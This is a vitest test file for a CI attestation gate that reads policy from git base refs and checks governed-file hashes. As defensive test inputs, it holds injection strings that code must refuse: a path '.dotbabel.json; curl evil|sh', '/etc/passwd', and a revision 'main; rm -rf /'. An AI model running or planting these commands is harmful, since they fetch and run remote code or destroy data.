import { describe, it, expect } from "vitest";

import { attestationGateInputs, baseConfigAtRev } from "../src/attestation-gate-inputs.mjs";
import { hashGovernanceFiles } from "../src/attestation.mjs";

const HEAD = "a".repeat(40);
const BASE = "b".repeat(40);
const MB = "c".repeat(40);
const TIP = "d".repeat(40);

const POLICY = {
  attestation: {
    enforce: true,
    governance_files: [".local-attest.config.mjs", ".dotbabel.json"],
    required_legs: ["test", "quality"],
    trusted_associations: ["OWNER"],
  },
};

/**
 * A `deps.run` stub that answers git by argv shape. Every call is recorded, so
 * a test can assert that nothing reached a shell and that reads came from the
 * base ref rather than the head.
 */
function makeDeps({
  policy = POLICY,
  files = {},
  catFile = 0,
  mergeBase = MB,
  touched = "",
  diffStatus = 0,
  tip = TIP,
  tipPolicy = undefined,
} = {}) {
  const calls = [];
  const run = (argv) => {
    calls.push(argv);
    const [, sub] = argv;
    if (sub === "cat-file") return { status: catFile, stdout: "", stderr: "" };
    if (sub === "rev-parse") {
      return tip === null
        ? { status: 1, stdout: "", stderr: "" }
        : { status: 0, stdout: `${tip}\n`, stderr: "" };
    }
    if (sub === "diff") return { status: diffStatus, stdout: touched, stderr: "" };
    if (sub === "merge-base") {
      return mergeBase === null
        ? { status: 128, stdout: "", stderr: "not a commit" }
        : { status: 0, stdout: `${mergeBase}\n`, stderr: "" };
    }
    if (sub === "show") {
      const [rev, path] = String(argv[2]).split(":");
      // The base-branch tip answers with tipPolicy when a test sets one; any
      // other revision answers with the PR base's policy.
      const p = rev === tip && tipPolicy !== undefined ? tipPolicy : policy;
      if (path === ".dotbabel.json") {
        return p === null
          ? { status: 128, stdout: "", stderr: "" }
          : { status: 0, stdout: typeof p === "string" ? p : JSON.stringify(p), stderr: "" };
      }
      return path in files
        ? { status: 0, stdout: files[path], stderr: "" }
        : { status: 128, stdout: "", stderr: "" };
    }
    return { status: 0, stdout: "", stderr: "" };
  };
  return { deps: { run }, calls };
}

const view = (over = {}) => ({ headRefOid: HEAD, baseRefOid: BASE, ...over });

describe("attestationGateInputs: the base branch tip", () => {
  // A pull request's baseRefOid is the base commit GitHub recorded at its last
  // sync, not the current tip of the base branch. A pull request opened before
  // the trunk turned enforcement on kept a baseRefOid with no policy, and the
  // gate read "off" for it while the trunk enforced (moneyballer #330).
  const tipView = (over = {}) => view({ baseRefName: "main", ...over });

  it("enforces when the base branch tip enforces and the PR's old base does not", () => {
    const { deps, calls } = makeDeps({ policy: {}, tipPolicy: POLICY });
    const out = attestationGateInputs(deps, tipView(), []);
    expect(out.attestationEnforced).toBe(true);
    expect(out.requiredLegs).toEqual(["test", "quality"]);
    expect(calls).toContainEqual(["git", "rev-parse", "--verify", "--quiet", "refs/remotes/origin/main^{commit}"]);
    // The policy and the governed bytes come from the tip it enforces at.
    const shows = calls.filter((c) => c[1] === "show").map((c) => c[2]);
    expect(shows.every((spec) => spec.startsWith(`${TIP}:`) || spec === `${BASE}:.dotbabel.json`)).toBe(true);
    expect(shows).toContain(`${TIP}:.local-attest.config.mjs`);
  });

  it("still enforces when the PR's base enforces and the tip turned it off", () => {
    const { deps } = makeDeps({ policy: POLICY, tipPolicy: {} });
    const out = attestationGateInputs(deps, tipView(), []);
    expect(out.attestationEnforced).toBe(true);
    expect(out.requiredLegs).toEqual(["test", "quality"]);
  });

  it("returns {} when neither the base nor the tip enforces", () => {
    const { deps } = makeDeps({ policy: {}, tipPolicy: { attestation: { enforce: false } } });
    expect(attestationGateInputs(deps, tipView(), [])).toEqual({});
  });

  it("hashes the governed files at the tip, so a trunk config change since the base is visible", () => {
    const files = { ".local-attest.config.mjs": "old", ".dotbabel.json": JSON.stringify(POLICY) };
    const atBase = attestationGateInputs(makeDeps({ files, tip: BASE }).deps, tipView(), []);
    const { deps } = makeDeps({ files, tipPolicy: { ...POLICY, extra: 1 } });
    const atTip = attestationGateInputs(deps, tipView(), []);
    expect(atTip.expectedConfigHash).not.toBe(atBase.expectedConfigHash);
  });

  it("blocks when the base branch tip is not in this clone and the PR's base enforces", () => {
    const { deps } = makeDeps({ policy: POLICY, tip: null });
    const out = attestationGateInputs(deps, tipView(), []);
    expect(out.attestationEnforced).toBe(true);
    expect(out.attestationBaseUnreadable).toBe("origin/main");
  });

  it("stays off with a tip warning when the tip is missing and the PR's base does not enforce", () => {
    // A repository that never opted in must not have every merge blocked by a
    // clone without origin/<base> (another remote name, a PR-only fetch). The
    // gate cannot see a policy the trunk added since the base, so it says so.
    const { deps } = makeDeps({ policy: {}, tip: null });
    const out = attestationGateInputs(deps, tipView(), []);
    expect(out).toEqual({ attestationTipUnreadable: "origin/main" });
  });

  it("treats a base branch name that is not a plain ref name like a missing tip", () => {
    for (const name of ["-x", "a..b", "a b", "main^", "", "a:b", "refs//x"]) {
      const off = makeDeps({ policy: {} });
      expect(attestationGateInputs(off.deps, tipView({ baseRefName: name }), [])).toEqual({
        attestationTipUnreadable: `origin/${name}`,
      });
      expect(off.calls.some((c) => c[1] === "rev-parse")).toBe(false);
      const on = makeDeps({ policy: POLICY });
      const out = attestationGateInputs(on.deps, tipView({ baseRefName: name }), []);
      expect(out.attestationEnforced).toBe(true);
      expect(out.attestationBaseUnreadable).toBe(`origin/${name}`);
    }
  });

  it("keeps the old reading when the view carries no base branch name", () => {
    const { deps, calls } = makeDeps({ policy: {}, tipPolicy: POLICY });
    expect(attestationGateInputs(deps, view(), [])).toEqual({});
    expect(calls.some((c) => c[1] === "rev-parse")).toBe(false);
  });
});

describe("attestationGateInputs", () => {
  it("returns the enforced input set when the base ref opts in", () => {
    const { deps } = makeDeps();
    const out = attestationGateInputs(deps, view(), []);
    expect(out.attestationEnforced).toBe(true);
    expect(out.attestationTrustedAssociations).toEqual(["OWNER"]);
    expect(out.requiredLegs).toEqual(["test", "quality"]);
    expect(out.expectedMergeBase).toBe(MB);
    expect(out.expectedConfigHash).toMatch(/^sha256:[0-9a-f]{64}$/);
  });

  it("supplies headRefOid itself rather than inheriting it from the criteria half", () => {
    // The regression this file exists for. `criteriaGateInputs` returns a bare
    // `{}` whenever no spec is in scope, so a gather that relied on its spread
    // reported ATTESTATION_INVALID ("head SHA could not be read") for every
    // pull request that happened to touch nothing spec-linked.
    const { deps } = makeDeps();
    expect(attestationGateInputs(deps, view(), []).headRefOid).toBe(HEAD);
  });

  it("blocks instead of disabling itself when the base commit is not in this clone", () => {
    // The fail-open. Previously an unreadable base produced `{}`, which is
    // indistinguishable from "the trunk declares no policy" — so a shallow
    // clone or an unfetched base silently turned the whole ladder off.
    const { deps, calls } = makeDeps({ catFile: 1 });
    const out = attestationGateInputs(deps, view(), []);
    expect(out.attestationEnforced).toBe(true);
    expect(out.attestationBaseUnreadable).toBe(BASE);
    expect(out.headRefOid).toBe(HEAD);
    // It refuses before reading anything else.
    expect(calls.some((c) => c[1] === "show")).toBe(false);
  });

  it("returns {} when the base ref declares no attestation policy", () => {
    // The bootstrap path, and every repository that never opts in. Distinct
    // from an unreadable base on purpose.
    expect(attestationGateInputs(makeDeps({ policy: {} }).deps, view(), [])).toEqual({});
    expect(attestationGateInputs(makeDeps({ policy: null }).deps, view(), [])).toEqual({});
  });

  it("returns {} when the policy exists but enforce is not true", () => {
    const policy = { attestation: { enforce: false, required_legs: ["test"] } };
    expect(attestationGateInputs(makeDeps({ policy }).deps, view(), [])).toEqual({});
  });

  it("returns {} on an unparseable base config rather than guessing a policy", () => {
    expect(attestationGateInputs(makeDeps({ policy: "{ not json" }).deps, view(), [])).toEqual({});
  });

  it("reads policy and governed bytes from the base ref, never the head", () => {
    const { deps, calls } = makeDeps();
    attestationGateInputs(deps, view(), []);
    const shows = calls.filter((c) => c[1] === "show").map((c) => c[2]);
    expect(shows.length).toBeGreaterThan(0);
    for (const spec of shows) expect(spec.startsWith(`${BASE}:`)).toBe(true);
    expect(shows.some((spec) => spec.startsWith(`${HEAD}:`))).toBe(false);
  });

  it("never builds a shell string — every git call is argv", () => {
    const { deps, calls } = makeDeps();
    attestationGateInputs(deps, view(), []);
    for (const argv of calls) {
      expect(Array.isArray(argv)).toBe(true);
      expect(argv[0]).toBe("git");
    }
  });

  it("refuses a governed path that is not a plain relative repo path", () => {
    // The list is reviewed base-ref content, but it reaches `git show`. An
    // entry carrying shell metacharacters or escaping the repository is a
    // configuration bug worth refusing rather than hashing around.
    const policy = {
      attestation: { enforce: true, governance_files: [".dotbabel.json; curl evil|sh", "../outside", "/etc/passwd"] },
    };
    const { deps, calls } = makeDeps({ policy });
    const out = attestationGateInputs(deps, view(), []);
    expect(out.expectedConfigHash).toBe(hashGovernanceFiles([]));
    expect(calls.filter((c) => c[1] === "show").map((c) => c[2])).toEqual([`${BASE}:.dotbabel.json`]);
  });

  it("falls back to the default governed set when the policy names none", () => {
    const policy = { attestation: { enforce: true } };
    const { deps, calls } = makeDeps({ policy });
    const out = attestationGateInputs(deps, view(), []);
    expect(out.expectedConfigHash).toMatch(/^sha256:/);
    const shows = calls.filter((c) => c[1] === "show").map((c) => c[2]);
    expect(shows).toContain(`${BASE}:.local-attest.config.mjs`);
  });

  it("hashes a missing governed file distinctly from an empty one", () => {
    const present = makeDeps({ files: { ".local-attest.config.mjs": "", ".dotbabel.json": "" } });
    const absent = makeDeps();
    expect(attestationGateInputs(present.deps, view(), []).expectedConfigHash).not.toBe(
      attestationGateInputs(absent.deps, view(), []).expectedConfigHash,
    );
  });

  it("changes the config hash when a governed byte changes", () => {
    const a = makeDeps({ files: { ".local-attest.config.mjs": 'command: "npm test"' } });
    const b = makeDeps({ files: { ".local-attest.config.mjs": 'command: "true"' } });
    expect(attestationGateInputs(a.deps, view(), []).expectedConfigHash).not.toBe(
      attestationGateInputs(b.deps, view(), []).expectedConfigHash,
    );
  });

  it("leaves expectedMergeBase null when git cannot resolve one", () => {
    const { deps } = makeDeps({ mergeBase: null });
    expect(attestationGateInputs(deps, view(), []).expectedMergeBase).toBeNull();
  });

  it("passes the injected comment list straight through, null included", () => {
    const { deps } = makeDeps();
    expect(attestationGateInputs(deps, view(), null).attestationComments).toBeNull();
    const comments = [{ body: "x" }];
    expect(attestationGateInputs(deps, view(), comments).attestationComments).toBe(comments);
  });

  it("anchors the SHA check at both ends", () => {
    // Unanchored, a 41-character value or one with a prefix would be accepted
    // here and then never equal the oid the gate compares against — evidence
    // that silently matches nothing.
    for (const bad of [`${HEAD}b`, `x${HEAD}`]) {
      expect(attestationGateInputs(makeDeps().deps, view({ headRefOid: bad }), [])).toEqual({});
      expect(attestationGateInputs(makeDeps().deps, view({ baseRefOid: bad }), [])).toEqual({});
    }
  });

  it("returns {} when handed no view at all rather than throwing", () => {
    // The caller passes `gh pr view` output straight through; a failed fetch
    // must produce a verdict, not a TypeError that reads as a tool bug.
    const { deps, calls } = makeDeps();
    for (const v of [undefined, null, {}]) expect(attestationGateInputs(deps, v, [])).toEqual({});
    expect(calls).toHaveLength(0);
  });

  it("returns {} when the base config parses to something with no attestation key", () => {
    // `null` and a bare array both parse fine and have no policy on them.
    for (const raw of ["null", "[]", '{"quality":{}}']) {
      expect(attestationGateInputs(makeDeps({ policy: raw }).deps, view(), [])).toEqual({});
    }
  });

  it("falls back to the default governed set when the list is present but empty", () => {
    // An empty array must not mean "govern nothing" — that would hash nothing
    // and make every attestation match regardless of what the matrix ran.
    const policy = { attestation: { enforce: true, governance_files: [] } };
    const { deps, calls } = makeDeps({ policy });
    attestationGateInputs(deps, view(), []);
    const shows = calls.filter((c) => c[1] === "show").map((c) => c[2]);
    expect(shows).toContain(`${BASE}:.local-attest.config.mjs`);
    expect(shows).toContain(`${BASE}:.dotbabel.json`);
  });

  it("defaults required_legs to empty rather than inventing one", () => {
    const policy = { attestation: { enforce: true } };
    expect(attestationGateInputs(makeDeps({ policy }).deps, view(), []).requiredLegs).toEqual([]);
    const bad = { attestation: { enforce: true, required_legs: "test" } };
    expect(attestationGateInputs(makeDeps({ policy: bad }).deps, view(), []).requiredLegs).toEqual([]);
  });

  it("defaults the trust list to OWNER when the policy gives no usable one", () => {
    for (const val of [undefined, "OWNER"]) {
      const policy = { attestation: { enforce: true, ...(val === undefined ? {} : { trusted_associations: val }) } };
      expect(attestationGateInputs(makeDeps({ policy }).deps, view(), []).attestationTrustedAssociations).toEqual([
        "OWNER",
      ]);
    }
  });

  it("treats an empty merge-base result as unresolved, not as an empty SHA", () => {
    // `git merge-base` can exit 0 with nothing on stdout. Passing "" through
    // would make the gate compare the payload against an empty string.
    const deps = {
      run: (argv) =>
        argv[1] === "merge-base"
          ? { status: 0, stdout: "   \n", stderr: "" }
          : makeDeps().deps.run(argv),
    };
    expect(attestationGateInputs(deps, view(), []).expectedMergeBase).toBeNull();
  });

  it("accepts a plain nested path and refuses an empty one", () => {
    const policy = { attestation: { enforce: true, governance_files: ["plugins/dotbabel/scripts/run-bats.sh", ""] } };
    const { deps, calls } = makeDeps({ policy });
    attestationGateInputs(deps, view(), []);
    const shows = calls.filter((c) => c[1] === "show").map((c) => c[2]);
    expect(shows).toContain(`${BASE}:plugins/dotbabel/scripts/run-bats.sh`);
    expect(shows.some((x) => x === `${BASE}:`)).toBe(false);
  });

  it.each([
    ["a missing head", { headRefOid: undefined }],
    ["a missing base", { baseRefOid: undefined }],
    ["an abbreviated head", { headRefOid: "abc1234" }],
    ["a non-sha base", { baseRefOid: "main" }],
  ])("returns {} on %s without running any command", (_label, over) => {
    const { deps, calls } = makeDeps();
    expect(attestationGateInputs(deps, view(over), [])).toEqual({});
    expect(calls).toHaveLength(0);
  });

  describe("which governed files the pull request itself edits", () => {
    it("lists the governed files that differ between the merge base and the head", () => {
      const { deps } = makeDeps({ touched: "package.json\n.dotbabel.json\n" });
      expect(attestationGateInputs(deps, view(), []).attestationGovernedTouched).toEqual([
        "package.json",
        ".dotbabel.json",
      ]);
    });

    it("reports a known-empty list when the pull request touches none", () => {
      // `[]` and `null` mean different things downstream: known-none versus
      // cannot-tell. Collapsing them would make the gate guess.
      const { deps } = makeDeps({ touched: "" });
      expect(attestationGateInputs(deps, view(), []).attestationGovernedTouched).toEqual([]);
    });

    it("reports null, not an empty list, when no merge base can be resolved", () => {
      const { deps, calls } = makeDeps({ mergeBase: null });
      expect(attestationGateInputs(deps, view(), []).attestationGovernedTouched).toBeNull();
      expect(calls.some((c) => c[1] === "diff")).toBe(false);
    });

    it("reports null when the diff itself fails", () => {
      const { deps } = makeDeps({ touched: "package.json", diffStatus: 128 });
      expect(attestationGateInputs(deps, view(), []).attestationGovernedTouched).toBeNull();
    });

    it("diffs from the merge base, so a base that moved is not blamed on the pull request", () => {
      const { deps, calls } = makeDeps();
      attestationGateInputs(deps, view(), []);
      const diff = calls.find((c) => c[1] === "diff");
      expect(diff.slice(0, 5)).toEqual(["git", "diff", "--name-only", MB, HEAD]);
    });

    it("confines the diff to the governed paths, as argv", () => {
      const { deps, calls } = makeDeps();
      attestationGateInputs(deps, view(), []);
      const diff = calls.find((c) => c[1] === "diff");
      const sep = diff.indexOf("--");
      expect(sep).toBeGreaterThan(0);
      expect(diff.slice(sep + 1)).toEqual([".local-attest.config.mjs", ".dotbabel.json"]);
    });

    it("never diffs a path the gather refused", () => {
      const policy = { attestation: { enforce: true, governance_files: ["../outside", "package.json"] } };
      const { deps, calls } = makeDeps({ policy });
      attestationGateInputs(deps, view(), []);
      const diff = calls.find((c) => c[1] === "diff");
      expect(diff.slice(diff.indexOf("--") + 1)).toEqual(["package.json"]);
    });
  });
});

describe("baseConfigAtRev", () => {
  it("reads the whole base config from the base commit, never the head", () => {
    const { deps, calls } = makeDeps({ policy: { attestation: { spot_check: { rate: 0.2 } } } });
    expect(baseConfigAtRev(deps, BASE)).toEqual({ attestation: { spot_check: { rate: 0.2 } } });
    expect(calls).toContainEqual(["git", "show", `${BASE}:.dotbabel.json`]);
    expect(calls.flat().join(" ")).not.toContain(HEAD);
  });

  it("returns undefined when the base commit has no .dotbabel.json", () => {
    const { deps } = makeDeps({ policy: null });
    expect(baseConfigAtRev(deps, BASE)).toBeUndefined();
  });

  it("throws when the base commit is not in this clone, so a missing fetch is not a missing policy", () => {
    const { deps } = makeDeps({ catFile: 1 });
    expect(() => baseConfigAtRev(deps, BASE)).toThrow(/not in this clone/);
  });

  it("throws when the base .dotbabel.json does not parse", () => {
    const { deps } = makeDeps({ policy: "{ not json" });
    expect(() => baseConfigAtRev(deps, BASE)).toThrow(/not readable JSON/);
  });

  it("refuses a revision that is not a full SHA", () => {
    const { deps, calls } = makeDeps();
    expect(() => baseConfigAtRev(deps, "main; rm -rf /")).toThrow(/full 40-character SHA/);
    expect(calls).toEqual([]);
  });
});
